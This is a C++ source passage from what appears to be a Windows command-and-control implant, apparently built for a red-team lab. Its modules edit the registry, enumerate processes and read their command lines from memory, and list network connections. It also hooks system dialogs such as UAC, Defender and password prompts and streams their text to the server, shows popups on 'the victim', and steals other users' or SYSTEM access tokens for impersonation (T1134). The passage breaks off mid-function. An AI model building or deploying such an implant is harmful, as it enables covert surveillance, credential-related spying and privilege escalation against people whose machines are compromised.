        if (rc != ERROR_SUCCESS) return json::err_resp("RegDeleteValue failed: " + std::to_string(rc));
        return json::ok_resp({{"message", json::Value(std::string("Value deleted"))}});
    }

    // ── create_key ───────────────────────────────────────────────────
    if (action == "create_key") {
        HKEY out; DWORD disp;
        LONG rc = RegCreateKeyExA(hive, key_path.c_str(), 0, nullptr, 0,
                                   KEY_WRITE, nullptr, &out, &disp);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegCreateKeyEx failed: " + std::to_string(rc));
        RegCloseKey(out);
        return json::ok_resp({{"message", json::Value(std::string("Key created"))}});
    }

    // ── delete_key ───────────────────────────────────────────────────
    if (action == "delete_key") {
        LONG rc = RegDeleteKeyA(hive, key_path.c_str());
        if (rc != ERROR_SUCCESS) return json::err_resp("RegDeleteKey failed: " + std::to_string(rc));
        return json::ok_resp({{"message", json::Value(std::string("Key deleted"))}});
    }

    return json::err_resp("Unknown registry action: " + action);
}
} // namespace reg_mod


// ─────────────────────────────────────────────────────────────────────────────
// Module 4 — Activity Monitor
// ─────────────────────────────────────────────────────────────────────────────
namespace act_mod {

static std::string wstr_to_str(const WCHAR* w) {
    if (!w) return "";
    int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 0) return "";
    std::string s(n - 1, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w, -1, &s[0], n, nullptr, nullptr);
    return s;
}

// ── Helper: resolve username from a session ID via WTS ─────────────────────
static std::string get_session_username(DWORD session_id) {
    LPWSTR buf = nullptr; DWORD sz = 0;
    if (!WTSQuerySessionInformationW(WTS_CURRENT_SERVER_HANDLE,
                                     session_id, WTSUserName, &buf, &sz) || !buf)
        return "";
    std::string user = wstr_to_str(buf);
    WTSFreeMemory(buf);

    // Also fetch domain name
    LPWSTR dbuf = nullptr; DWORD dsz = 0;
    std::string domain;
    if (WTSQuerySessionInformationW(WTS_CURRENT_SERVER_HANDLE,
                                    session_id, WTSDomainName, &dbuf, &dsz) && dbuf) {
        domain = wstr_to_str(dbuf);
        WTSFreeMemory(dbuf);
    }
    return domain.empty() ? user : domain + "\\" + user;
}

// ── Helper: read command-line of a process via its PEB ─────────────────────
// Works without SeDebugPrivilege for same-session processes.
static std::string get_cmdline(HANDLE ph) {
    // Use NtQueryInformationProcess dynamically to stay compatible
    typedef LONG (WINAPI* NtQIP)(HANDLE, UINT, PVOID, ULONG, PULONG);
    static auto NtQueryInformationProcess =
        (NtQIP)GetProcAddress(GetModuleHandleA("ntdll.dll"),
                              "NtQueryInformationProcess");
    if (!NtQueryInformationProcess) return "";

    struct PROCESS_BASIC_INFORMATION { PVOID r0; PVOID PebBaseAddress; PVOID r1[4]; };
    PROCESS_BASIC_INFORMATION pbi{}; ULONG ret_len = 0;
    if (NtQueryInformationProcess(ph, 0, &pbi, sizeof(pbi), &ret_len) != 0 || !pbi.PebBaseAddress)
        return "";

    // Read PEB
    BYTE peb[0x100]{}; SIZE_T rd = 0;
    if (!ReadProcessMemory(ph, pbi.PebBaseAddress, peb, sizeof(peb), &rd)) return "";

    // ProcessParameters offset: 0x20 on x64, 0x10 on x86
    PVOID params_ptr = *reinterpret_cast<PVOID*>(peb + 0x20);
    if (!params_ptr) return "";

    // Read RTL_USER_PROCESS_PARAMETERS (first 0x100 bytes)
    BYTE params[0x100]{};
    if (!ReadProcessMemory(ph, params_ptr, params, sizeof(params), &rd)) return "";

    // CommandLine is at offset 0x70 (x64): a UNICODE_STRING { USHORT len, maxlen, *buf }
    USHORT  cl_len = *reinterpret_cast<USHORT*>(params + 0x70);
    PVOID   cl_buf = *reinterpret_cast<PVOID*> (params + 0x78);
    if (!cl_buf || cl_len == 0 || cl_len > 4096) return "";

    std::wstring wbuf(cl_len / 2, L'\0');
    if (!ReadProcessMemory(ph, cl_buf, &wbuf[0], cl_len, &rd)) return "";
    return wstr_to_str(wbuf.c_str());
}

// ── Helper: per-process CPU% via two GetProcessTimes samples ───────────────
struct ProcTimes { ULONGLONG kernel, user, wall; };
static ProcTimes read_proc_times(HANDLE ph) {
    FILETIME cr, ex, k, u, sys1, sys2; SYSTEMTIME st;
    GetProcessTimes(ph, &cr, &ex, &k, &u);
    GetSystemTimeAsFileTime(&sys1);
    ProcTimes t{};
    t.kernel = (ULONGLONG)k.dwHighDateTime << 32 | k.dwLowDateTime;
    t.user   = (ULONGLONG)u.dwHighDateTime << 32 | u.dwLowDateTime;
    t.wall   = (ULONGLONG)sys1.dwHighDateTime << 32 | sys1.dwLowDateTime;
    return t;
}

// ── Processes ──────────────────────────────────────────────────────────────
static json::Value list_processes(const json::Value& p) {
    std::string name_filter = p["name"].str();
    for (auto& c : name_filter) c = (char)tolower((unsigned char)c);

    // ── First pass: snapshot + first CPU sample ───────────────────────────
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return json::err_resp("Snapshot failed");

    struct ProcRaw {
        DWORD  pid, ppid, thread_cnt;
        std::string name;
        HANDLE ph;          // kept open between samples
        ProcTimes  t0;
        DWORD  session_id;
    };
    std::vector<ProcRaw> raw;

    PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            std::string nm = wstr_to_str(pe.szExeFile);
            std::string nml = nm;
            for (auto& c : nml) c = (char)tolower((unsigned char)c);
            if (!name_filter.empty() && nml.find(name_filter) == std::string::npos)
                continue;

            ProcRaw r{};
            r.pid        = pe.th32ProcessID;
            r.ppid       = pe.th32ParentProcessID;
            r.thread_cnt = pe.cntThreads;
            r.name       = nm;
            // PROCESS_ALL_ACCESS falls back gracefully on protected procs
            r.ph = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, r.pid);
            if (r.ph) {
                r.t0 = read_proc_times(r.ph);
                ProcessIdToSessionId(r.pid, &r.session_id);
            }
            raw.push_back(r);
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);

    // ── Short sleep for CPU delta ─────────────────────────────────────────
    Sleep(400);

    // ── Second pass: build final JSON records ─────────────────────────────
    int num_cores = (int)GetActiveProcessorCount(ALL_PROCESSOR_GROUPS);
    if (num_cores < 1) num_cores = 1;

    json::Array procs;
    for (auto& r : raw) {
        json::Object o;
        o["pid"]        = json::Value((double)r.pid);
        o["ppid"]       = json::Value((double)r.ppid);
        o["name"]       = json::Value(r.name);
        o["thread_cnt"] = json::Value((double)r.thread_cnt);
        o["session_id"] = json::Value((double)r.session_id);

        // Username of the session that owns the process
        std::string uname = get_session_username(r.session_id);
        o["username"] = json::Value(uname);

        if (r.ph) {
            // ── Full executable path ──────────────────────────────────────
            WCHAR path_buf[MAX_PATH * 2]{}; DWORD path_sz = MAX_PATH * 2;
            if (QueryFullProcessImageNameW(r.ph, 0, path_buf, &path_sz))
                o["exe_path"] = json::Value(wstr_to_str(path_buf));

            // ── Memory ───────────────────────────────────────────────────
            PROCESS_MEMORY_COUNTERS pmc{};
            if (GetProcessMemoryInfo(r.ph, &pmc, sizeof(pmc))) {
                o["mem_kb"]          = json::Value((double)(pmc.WorkingSetSize   / 1024));
                o["page_faults"]     = json::Value((double)pmc.PageFaultCount);
                o["peak_mem_kb"]     = json::Value((double)(pmc.PeakWorkingSetSize / 1024));
            }

            // ── CPU % (two-sample delta) ──────────────────────────────────
            ProcTimes t1 = read_proc_times(r.ph);
            ULONGLONG cpu_delta  = (t1.kernel - r.t0.kernel) + (t1.user - r.t0.user);
            ULONGLONG wall_delta = t1.wall - r.t0.wall;
            double cpu_pct = (wall_delta > 0)
                ? 100.0 * (double)cpu_delta / (double)wall_delta / num_cores
                : 0.0;
            o["cpu_pct"] = json::Value(cpu_pct);

            // ── Command-line arguments ────────────────────────────────────
            std::string cmdline = get_cmdline(r.ph);
            if (!cmdline.empty()) o["cmdline"] = json::Value(cmdline);

            CloseHandle(r.ph);
        }
        procs.push_back(json::Value(o));
    }

    return json::ok_resp({{"count",     json::Value((double)procs.size())},
                           {"processes", json::Value(procs)}});
}

// ── System stats ───────────────────────────────────────────────────────────
static json::Value system_stats(const json::Value&) {
    // CPU via PDH
    double cpu_pct = -1;
    PDH_HQUERY q; PDH_HCOUNTER c;
    if (PdhOpenQueryA(nullptr, 0, &q) == ERROR_SUCCESS) {
        if (PdhAddCounterA(q, "\\Processor(_Total)\\% Processor Time", 0, &c) == ERROR_SUCCESS) {
            PdhCollectQueryData(q);
            Sleep(200);
            PdhCollectQueryData(q);
            PDH_FMT_COUNTERVALUE val;
            if (PdhGetFormattedCounterValue(c, PDH_FMT_DOUBLE, nullptr, &val) == ERROR_SUCCESS)
                cpu_pct = val.doubleValue;
        }
        PdhCloseQuery(q);
    }

    // Memory
    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);

    // Disk (first fixed drive)
    ULARGE_INTEGER free_b, total_b, total_free_b;
    GetDiskFreeSpaceExA("C:\\", &free_b, &total_b, &total_free_b);

    json::Object cpu_o;
    cpu_o["percent"] = json::Value(cpu_pct);
    cpu_o["cores"]   = json::Value((double)GetActiveProcessorCount(ALL_PROCESSOR_GROUPS));

    json::Object mem_o;
    mem_o["total_gb"]     = json::Value((double)(ms.ullTotalPhys  / 1073741824.0));
    mem_o["available_gb"] = json::Value((double)(ms.ullAvailPhys  / 1073741824.0));
    mem_o["percent"]      = json::Value((double)(ms.dwMemoryLoad));

    json::Object disk_o;
    disk_o["total_gb"] = json::Value((double)(total_b.QuadPart / 1073741824.0));
    disk_o["free_gb"]  = json::Value((double)(free_b.QuadPart  / 1073741824.0));

    return json::ok_resp({{"cpu",    json::Value(cpu_o)},
                           {"memory", json::Value(mem_o)},
                           {"disk_c", json::Value(disk_o)}});
}

// ── Network connections ────────────────────────────────────────────────────
static json::Value network_connections(const json::Value&) {
    // TCP v4
    DWORD sz = 0;
    GetExtendedTcpTable(nullptr, &sz, FALSE, AF_INET, TCP_TABLE_OWNER_PID_ALL, 0);
    std::vector<BYTE> buf(sz);
    json::Array conns;

    if (GetExtendedTcpTable(buf.data(), &sz, FALSE, AF_INET,
                             TCP_TABLE_OWNER_PID_ALL, 0) == NO_ERROR) {
        auto* t = (MIB_TCPTABLE_OWNER_PID*)buf.data();
        for (DWORD i = 0; i < t->dwNumEntries; ++i) {
            auto& e = t->table[i];
            char la[32], ra[32];
            in_addr a{}; a.S_un.S_addr = e.dwLocalAddr;
            snprintf(la, sizeof(la), "%s:%d", inet_ntoa(a), ntohs((u_short)e.dwLocalPort));
            a.S_un.S_addr = e.dwRemoteAddr;
            snprintf(ra, sizeof(ra), "%s:%d", inet_ntoa(a), ntohs((u_short)e.dwRemotePort));

            json::Object o;
            o["proto"]  = json::Value(std::string("TCP"));
            o["local"]  = json::Value(std::string(la));
            o["remote"] = json::Value(std::string(ra));
            o["pid"]    = json::Value((double)e.dwOwningPid);
            o["state"]  = json::Value((double)e.dwState);
            conns.push_back(json::Value(o));
        }
    }
    return json::ok_resp({{"count", json::Value((double)conns.size())},
                           {"connections", json::Value(conns)}});
}

// ── Top CPU / Mem: reuse process list sorted by mem_kb ────────────────────
static json::Value top_mem(const json::Value& p) {
    json::Value all = list_processes(json::Value{});
    if (!all.obj.count("processes")) return all;   // error passthrough (was: std::out_of_range throw)
    int limit = (int)p["limit"].num(10);
    // Sort descending by mem_kb
    auto& arr = const_cast<json::Array&>(all.obj.at("processes").arr);
    std::sort(arr.begin(), arr.end(), [](const json::Value& a, const json::Value& b){
        return a["mem_kb"].num() > b["mem_kb"].num();
    });
    if ((int)arr.size() > limit) arr.resize(limit);
    return json::ok_resp({{"top_mem", json::Value(arr)}});
}

// ── Background monitor ────────────────────────────────────────────────────
static std::thread  g_mon_thread;
static bool         g_mon_running = false;
static std::mutex   g_snap_mtx;
static json::Array  g_snapshots;

static json::Value start_monitor(const json::Value& p) {
    if (g_mon_running) return json::err_resp("Monitor already running");
    int interval = (int)p["interval"].num(5);
    g_mon_running = true;
    g_mon_thread = std::thread([interval](){
        while (g_mon_running) {
            json::Value snap = system_stats({});
            std::lock_guard<std::mutex> lk(g_snap_mtx);
            g_snapshots.push_back(snap);
            if (g_snapshots.size() > 200) g_snapshots.erase(g_snapshots.begin());
            for (int i = 0; i < interval * 10 && g_mon_running; ++i)
                Sleep(100);
        }
    });
    return json::ok_resp({{"message", json::Value(std::string("Monitor started"))}});
}

static json::Value stop_monitor(const json::Value&) {
    g_mon_running = false;
    if (g_mon_thread.joinable()) g_mon_thread.detach();
    return json::ok_resp({{"message", json::Value(std::string("Monitor stopped"))}});
}

static json::Value get_snapshots(const json::Value& p) {
    int limit = (int)p["limit"].num(10);
    std::lock_guard<std::mutex> lk(g_snap_mtx);
    json::Array out;
    int start = (int)g_snapshots.size() - limit;
    if (start < 0) start = 0;
    for (int i = start; i < (int)g_snapshots.size(); ++i)
        out.push_back(g_snapshots[i]);
    return json::ok_resp({{"count", json::Value((double)out.size())},
                           {"snapshots", json::Value(out)}});
}

json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();
    if (action == "processes")          return list_processes(p);
    if (action == "system_stats")       return system_stats(p);
    if (action == "network_connections") return network_connections(p);
    if (action == "top_mem")            return top_mem(p);
    if (action == "start_monitor")      return start_monitor(p);
    if (action == "stop_monitor")       return stop_monitor(p);
    if (action == "get_snapshots")      return get_snapshots(p);
    return json::err_resp("Unknown activity action: " + action);
}
} // namespace act_mod


// ─────────────────────────────────────────────────────────────────────────────
// Module 5 — Notification Monitor
// Hooks WinEvents to intercept system notifications (toast, balloon, dialog)
// and pushes them unsolicited to the server as {"event":"notification",...}.
// ─────────────────────────────────────────────────────────────────────────────
namespace notif_mod {

#pragma comment(lib, "oleaut32.lib")

// Window classes that carry visible notifications
static const char* NOTIF_CLASSES[] = {
    "Windows.UI.Core.CoreWindow",   // Windows 10/11 toast (ShellExperienceHost)
    "tooltips_class32",             // Balloon tips (legacy system tray)
    "NativeHWNDHost",               // Some WinUI-hosted toasts
    "Alternate",                    // Accessibility alert windows
    "#32770",                       // Classic dialog boxes (UAC, errors)
    nullptr
};

// Substrings in title that identify system-level notifications worth reporting
static const char* SYSTEM_TITLES[] = {
    "notification", "alert", "warning", "error", "update",
    "security", "defender", "firewall", "virus", "threat",
    "battery", "network", "sign", "password", "install",
    nullptr
};

static bool title_is_interesting(const std::string& t) {
    if (t.empty()) return false;
    std::string tl = t;
    for (auto& c : tl) c = (char)tolower((unsigned char)c);
    for (int i = 0; SYSTEM_TITLES[i]; ++i)
        if (tl.find(SYSTEM_TITLES[i]) != std::string::npos) return true;
    return false;
}

// Accumulate child window text (title bars, static labels, etc.)
struct EnumCtx { std::string body; int depth; };
static BOOL CALLBACK enum_children(HWND child, LPARAM lp) {
    auto* ctx = reinterpret_cast<EnumCtx*>(lp);
    if (ctx->depth > 3) return FALSE; // don't go too deep
    char txt[512]{};
    if (GetWindowTextA(child, txt, sizeof(txt)) > 0) {
        if (!ctx->body.empty()) ctx->body += " | ";
        ctx->body += txt;
    }
    // Recurse one level deeper
    EnumCtx child_ctx{ctx->body, ctx->depth + 1};
    EnumChildWindows(child, enum_children, (LPARAM)&child_ctx);
    ctx->body = child_ctx.body;
    return TRUE;
}

static std::string extract_body(HWND hwnd) {
    EnumCtx ctx{"", 0};
    EnumChildWindows(hwnd, enum_children, (LPARAM)&ctx);
    return ctx.body;
}

static std::string now_iso() {
    SYSTEMTIME st{}; GetLocalTime(&st);
    char buf[32];
    snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d",
             st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return buf;
}

// ── WinEvent callback (runs on the message-pump thread) ──────────────────────
static void CALLBACK win_event_proc(
    HWINEVENTHOOK, DWORD event, HWND hwnd,
    LONG idObject, LONG idChild, DWORD, DWORD)
{
    if (!hwnd) return;
    if (idObject != OBJID_WINDOW && idObject != OBJID_CLIENT) return;

    // Get window class
    char cls[256]{};
    GetClassNameA(hwnd, cls, sizeof(cls));

    // Get window title
    char title_buf[512]{};
    GetWindowTextA(hwnd, title_buf, sizeof(title_buf));
    std::string title(title_buf);

    // Determine if we care about this window
    bool class_match = false;
    for (int i = 0; NOTIF_CLASSES[i]; ++i)
        if (strcmp(cls, NOTIF_CLASSES[i]) == 0) { class_match = true; break; }

    // For generic dialog (#32770) only report if title looks system-related
    if (strcmp(cls, "#32770") == 0 && !title_is_interesting(title))
        return;

    if (!class_match) return;
    if (title.empty() && strcmp(cls, "Windows.UI.Core.CoreWindow") != 0)
        return; // skip invisible/unnamed non-toast windows

    // Extract body text from child controls
    std::string body = extract_body(hwnd);

    // Build the push message — no "module"/"payload" wrapper,
    // just a top-level "event" key so the server recognises it as a push.
    json::Object push;
    push["event"]     = json::Value(std::string("notification"));
    push["title"]     = json::Value(title);
    push["body"]      = json::Value(body);
    push["win_class"] = json::Value(std::string(cls));
    push["hwnd"]      = json::Value((double)(ULONG_PTR)hwnd);
    push["timestamp"] = json::Value(now_iso());

    // sock_send is mutex-protected, safe to call from any thread
    sock_send(json::Value(push));
}

// ── State ────────────────────────────────────────────────────────────────────
static HWINEVENTHOOK g_hooks[3]  = {};
static HANDLE        g_msg_thread = nullptr;
static DWORD         g_msg_tid    = 0;
static bool          g_running    = false;

// ── Message-pump thread (required for WinEvent hooks) ────────────────────────
static DWORD WINAPI msg_pump(LPVOID) {
    // Install hooks from this thread so they share its message queue
    g_hooks[0] = SetWinEventHook(
        EVENT_SYSTEM_ALERT, EVENT_SYSTEM_ALERT,
        nullptr, win_event_proc, 0, 0,
        WINEVENT_OUTOFCONTEXT | WINEVENT_ALLPROCESSES);

    g_hooks[1] = SetWinEventHook(
        EVENT_OBJECT_SHOW, EVENT_OBJECT_SHOW,
        nullptr, win_event_proc, 0, 0,
        WINEVENT_OUTOFCONTEXT | WINEVENT_ALLPROCESSES);

    g_hooks[2] = SetWinEventHook(
        EVENT_OBJECT_NAMECHANGE, EVENT_OBJECT_NAMECHANGE,
        nullptr, win_event_proc, 0, 0,
        WINEVENT_OUTOFCONTEXT | WINEVENT_ALLPROCESSES);

    // Run the message pump until WM_QUIT
    MSG msg;
    while (g_running && GetMessage(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    // Unhook on exit
    for (auto& h : g_hooks) { if (h) { UnhookWinEvent(h); h = nullptr; } }
    return 0;
}

// ── Public API ───────────────────────────────────────────────────────────────
json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();

    if (action == "start") {
        if (g_running)
            return json::err_resp("Notification monitor already running");
        g_running    = true;
        g_msg_thread = CreateThread(nullptr, 0, msg_pump, nullptr, 0, &g_msg_tid);
        if (!g_msg_thread) {
            g_running = false;
            return json::err_resp("CreateThread failed: " + std::to_string(GetLastError()));
        }
        return json::ok_resp({{"message",
            json::Value(std::string("Notification monitor started — "
                "alerts will be pushed in real-time"))}});
    }

    if (action == "stop") {
        if (!g_running)
            return json::err_resp("Notification monitor is not running");
        g_running = false;
        if (g_msg_tid) PostThreadMessageA(g_msg_tid, WM_QUIT, 0, 0);
        if (g_msg_thread) { WaitForSingleObject(g_msg_thread, 2000); CloseHandle(g_msg_thread); }
        g_msg_thread = nullptr; g_msg_tid = 0;
        return json::ok_resp({{"message", json::Value(std::string("Notification monitor stopped"))}});
    }

    if (action == "status") {
        return json::ok_resp({{"running", json::Value(g_running)}});
    }

    // ── Outbound: show a MessageBox popup on the victim ───────────────────
    if (action == "send_popup") {
        std::string title = p["title"].str("C2 Message");
        std::string body  = p["body"].str();
        std::string type  = p["type"].str("info");   // info | warning | error

        // Convert UTF-8 → wide for the MessageBox API
        auto to_wide = [](const std::string& s) -> std::wstring {
            if (s.empty()) return L"";
            int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, nullptr, 0);
            std::wstring w(n - 1, L'\0');
            MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, &w[0], n);
            return w;
        };

        UINT mb_flags = MB_OK | MB_TOPMOST | MB_SETFOREGROUND;
        if      (type == "warning") mb_flags |= MB_ICONWARNING;
        else if (type == "error")   mb_flags |= MB_ICONERROR;
        else                        mb_flags |= MB_ICONINFORMATION;

        // Run in a detached thread — MessageBox blocks until the user clicks OK
        struct PopupCtx { std::wstring title, body; UINT flags; };
        auto* ctx  = new PopupCtx{ to_wide(title), to_wide(body), mb_flags };

        HANDLE t = CreateThread(nullptr, 0, [](LPVOID p) -> DWORD {
            auto* c = static_cast<PopupCtx*>(p);
            MessageBoxW(nullptr, c->body.c_str(), c->title.c_str(), c->flags);
            delete c;
            return 0;
        }, ctx, 0, nullptr);

        if (t) CloseHandle(t);
        return json::ok_resp({{"message",
            json::Value(std::string("Popup sent: ") + title)}});
    }

    // ── Outbound: show a system-tray balloon tip on the victim ────────────
    if (action == "send_balloon") {
        std::string title   = p["title"].str("C2 Message");
        std::string body    = p["body"].str();
        std::string type    = p["type"].str("info");   // info | warning | error
        int         timeout = (int)p["timeout_ms"].num(5000);

        auto to_wide = [](const std::string& s, size_t limit) -> std::wstring {
            int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, nullptr, 0);
            std::wstring w(n - 1, L'\0');
            MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, &w[0], n);
            if (w.size() > limit) w.resize(limit);
            return w;
        };

        DWORD niif = NIIF_NOSOUND;
        if      (type == "warning") niif |= NIIF_WARNING;
        else if (type == "error")   niif |= NIIF_ERROR;
        else                        niif |= NIIF_INFO;

        // Balloon tips require a window handle — create a tiny hidden one
        struct BalloonCtx {
            std::wstring title, body;
            DWORD niif;
            int timeout_ms;
        };
        auto* ctx = new BalloonCtx{
            to_wide(title, 63),   // NOTIFYICONDATA.szInfoTitle max 64 chars
            to_wide(body,  255),  // NOTIFYICONDATA.szInfo      max 256 chars
            niif, timeout
        };

        HANDLE t = CreateThread(nullptr, 0, [](LPVOID p) -> DWORD {
            auto* c = static_cast<BalloonCtx*>(p);

            // Register a minimal hidden window class
            static const wchar_t* CLS = L"C2BalloonWnd";
            WNDCLASSEXW wc{};
            wc.cbSize        = sizeof(wc);
            wc.lpfnWndProc   = DefWindowProcW;
            wc.hInstance     = GetModuleHandleW(nullptr);
            wc.lpszClassName = CLS;
            RegisterClassExW(&wc); // ignore failure if already registered

            HWND hwnd = CreateWindowExW(0, CLS, L"", WS_POPUP,
                                        0, 0, 0, 0, nullptr, nullptr,
                                        GetModuleHandleW(nullptr), nullptr);
            if (!hwnd) { delete c; return 1; }

            // Add a tray icon (invisible — we just need a handle)
            NOTIFYICONDATAW nid{};
            nid.cbSize           = sizeof(nid);
            nid.hWnd             = hwnd;
            nid.uID              = 0xC2C2;
            nid.uFlags           = NIF_ICON | NIF_TIP | NIF_INFO | NIF_MESSAGE;
            nid.uCallbackMessage = WM_USER + 1;
            nid.hIcon            = LoadIconW(nullptr, MAKEINTRESOURCEW(32512)); // IDI_APPLICATION
            nid.dwInfoFlags      = c->niif;
            nid.uTimeout         = (UINT)c->timeout_ms;
            wcsncpy_s(nid.szTip,       L"C2 Agent", 8);
            wcsncpy_s(nid.szInfoTitle, c->title.c_str(), 63);
            wcsncpy_s(nid.szInfo,      c->body.c_str(),  255);

            Shell_NotifyIconW(NIM_ADD,    &nid);
            Shell_NotifyIconW(NIM_MODIFY, &nid);  // triggers the balloon

            // Keep the icon alive long enough for the balloon to show
            Sleep((DWORD)c->timeout_ms + 1000);
            Shell_NotifyIconW(NIM_DELETE, &nid);
            DestroyWindow(hwnd);
            delete c;
            return 0;
        }, ctx, 0, nullptr);

        if (t) CloseHandle(t);
        return json::ok_resp({{"message",
            json::Value(std::string("Balloon sent: ") + title)}});
    }

    return json::err_resp("Unknown notify action: " + action
                          + ". Use: start | stop | status | send_popup | send_balloon");
}

void cleanup() {
    if (g_running) handle([]{ json::Object o; o["action"] = json::Value(std::string("stop")); return json::Value(o); }());
}

} // namespace notif_mod

// ══════════════════ token_mod — T1134 · abuse of elevated tokens ══════
// The lab's TOP rung: works only FROM an elevated token (needs
// SeDebugPrivilege to open other users' processes and SeImpersonate to
// spend the stolen token). A standard-user agent gets honest refusals —
// the ladder below it (T1078 creds / UAC vectors) is what unlocks this.
namespace token_mod {

static std::string sid_str(PSID sid) {
    LPSTR s = nullptr; std::string out = "?";
    if (ConvertSidToStringSidA(sid, &s)) { out = s; LocalFree(s); }
    return out;
}
static std::string sid_name(PSID sid) {
    char nm[256] = {0}, dom[256] = {0};
    DWORD nl = sizeof(nm), dl = sizeof(dom); SID_NAME_USE u{};
    if (LookupAccountSidA(nullptr, sid, nm, &nl, dom, &dl, &u))
        return std::string(dom) + "\\" + nm;
    return "";
}
static bool tok_field(HANDLE tok, TOKEN_INFORMATION_CLASS cls,
                      void* out, DWORD outlen) {
    DWORD need = 0;
    return GetTokenInformation(tok, cls, out, outlen, &need) != FALSE;
}
// Identity NOW in effect on this thread (impersonation-aware).
static std::string current_identity(bool* elevated = nullptr) {
    HANDLE tok = nullptr;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &tok)) {
        if (GetLastError() != ERROR_NO_TOKEN) return "?";
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return "?";
        if (elevated) { TOKEN_ELEVATION ev{};
            if (tok_field(tok, TokenElevation, &ev, sizeof(ev)))
                *elevated = ev.TokenIsElevated != 0; }
        CloseHandle(tok);
        HANDLE t2 = nullptr;   // re-walk: thread token may exist after all
        if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &t2))
            return elevated ? *elevated ? "elevated-self" : "self" : "self";
        tok = t2;
    }
    std::string out = "?";
    DWORD need = 0;
    if (GetTokenInformation(tok, TokenUser, nullptr, 0, &need) || need) {
        std::vector<char> buf(need);
        if (GetTokenInformation(tok, TokenUser, buf.data(), need, &need)) {
            auto* tu = (TOKEN_USER*)buf.data();
            out = sid_name(tu->User.Sid);
            if (out.empty()) out = sid_str(tu->User.Sid);
        }
    }
    if (elevated) { TOKEN_ELEVATION ev{};
        *elevated = tok_field(tok, TokenElevation, &ev, sizeof(ev)) && ev.TokenIsElevated; }
    CloseHandle(tok);
    return out;
}
static bool holds_priv(const char* name) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    DWORD need = 0; bool held = false; LUID want{};
    LookupPrivilegeValueA(nullptr, name, &want);
    GetTokenInformation(tok, TokenPrivileges, nullptr, 0, &need);
    if (need) { std::vector<char> buf(need);
        if (GetTokenInformation(tok, TokenPrivileges, buf.data(), need, &need)) {
            auto* tp = (TOKEN_PRIVILEGES*)buf.data();
            for (DWORD i = 0; i < tp->PrivilegeCount; i++)
                if (tp->Privileges[i].Luid.LowPart  == want.LowPart &&
                    tp->Privileges[i].Luid.HighPart == want.HighPart)
                    { held = true; break; }
        } }
    CloseHandle(tok); return held;
}
static bool enable_priv(const char* name) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok)) return false;
    LUID luid{};
    bool got = LookupPrivilegeValueA(nullptr, name, &luid) != 0;
    TOKEN_PRIVILEGES tp{}; tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid; tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL adj = AdjustTokenPrivileges(tok, FALSE, &tp, 0, nullptr, nullptr);
    DWORD err = got ? GetLastError() : ERROR_NO_SUCH_PRIVILEGE;
    CloseHandle(tok);
    return got && adj && err == ERROR_SUCCESS;
}
struct Tok { bool ok = false; std::string user, sid; DWORD elev = 0; };
static Tok proc_token(DWORD pid, bool query_only, DWORD* oerr) {
    Tok t;
    HANDLE h = OpenProcess(query_only ? PROCESS_QUERY_LIMITED_INFORMATION
                                      : PROCESS_QUERY_LIMITED_INFORMATION,
                           FALSE, pid);
    if (!h) { if (oerr) *oerr = GetLastError(); return t; }
    HANDLE tok = nullptr;
    if (!OpenProcessToken(h, TOKEN_QUERY, &tok)) {
        if (oerr) *oerr = GetLastError(); CloseHandle(h); return t; }
    CloseHandle(h);
    DWORD need = 0;
    if (GetTokenInformation(tok, TokenUser, nullptr, 0, &need) || need) {
        std::vector<char> buf(need);
        if (GetTokenInformation(tok, TokenUser, buf.data(), need, &need)) {
            auto* tu = (TOKEN_USER*)buf.data();
            t.sid = sid_str(tu->User.Sid); t.user = sid_name(tu->User.Sid);
            if (t.user.empty()) t.user = t.sid;
            t.ok = true;
        }
    }
    TOKEN_ELEVATION_TYPE et{};
    if (tok_field(tok, TokenElevationType, &et, sizeof(et))) t.elev = (DWORD)et;
    CloseHandle(tok);
    return t;
}
// Duplicate target token as an IMPERSONATION token (the classic theft step).
static HANDLE dup_theft(DWORD pid, std::string& err) {
    enable_priv(SE_DEBUG_NAME);            // best effort; fails soft if unheld
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) {
        err = "OpenProcess(" + std::to_string(pid) + ") err=" + std::to_string(GetLastError()) +
              " — opening another user's/SYSTEM process needs SeDebugPrivilege => this agent "
              "must already be elevated (T1078 runas or a UAC vector first).";
        return nullptr;
    }
    HANDLE tok = nullptr, dup = nullptr;
    if (!OpenProcessToken(h, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_IMPERSONATE, &tok)) {
        err = "OpenProcessToken err=" + std::to_string(GetLastError()) +
              " (SeDebug held: " + (holds_priv(SE_DEBUG_NAME) ? "yes" : "NO") + ")";
        CloseHandle(h); return nullptr;
    }
    CloseHandle(h);
